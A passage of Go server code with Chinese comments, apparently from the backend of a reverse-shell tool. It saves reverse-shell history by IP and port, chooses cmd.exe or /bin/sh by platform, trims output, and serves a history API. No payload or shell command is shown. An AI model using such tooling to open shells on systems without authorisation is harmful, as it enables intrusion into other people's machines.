	if err := s.store.SaveReverseShellHistory(ctx, req.IP, strconv.Itoa(port),
		firstNonEmpty(req.Category, "normal"), histMethod); err != nil {
		slog.Warn("反向 Shell 历史记录写入失败", "err", err)
	}
	writeJSON(w, http.StatusOK, out)
}

func revshellPlatform(isWindows bool) (osDetected, interpreter string) {
	if isWindows {
		return "windows", "cmd.exe"
	}
	return "linux", "/bin/sh"
}

// clipRevshellResponse 限制诊断输出大小，不在 UTF-8 字符中间截断。
func clipRevshellResponse(raw string) string {
	raw = strings.ToValidUTF8(raw, "\uFFFD")
	const limit = 4096
	if len(raw) <= limit {
		return raw
	}
	n := limit
	for !utf8.RuneStart(raw[n]) {
		n--
	}
	return raw[:n] + "..."
}

// handleRevshellHistory 处理 GET /api/reverse-shell/history（历史 + 最近一次配置）。
func (s *Server) handleRevshellHistory(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodGet {
		methodNotAllowed(w, http.MethodGet)
		return
	}
	if !s.toolReady(w) {
		return
	}
	list, err := s.store.ListReverseShellHistory(r.Context(), 10)
	if err != nil {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": err.Error(), "entries": []any{}})
		return
	}
	last, _ := s.store.LastReverseShellConfig(r.Context())
	writeJSON(w, http.StatusOK, map[string]any{"success": true, "entries": list, "last": last})
}
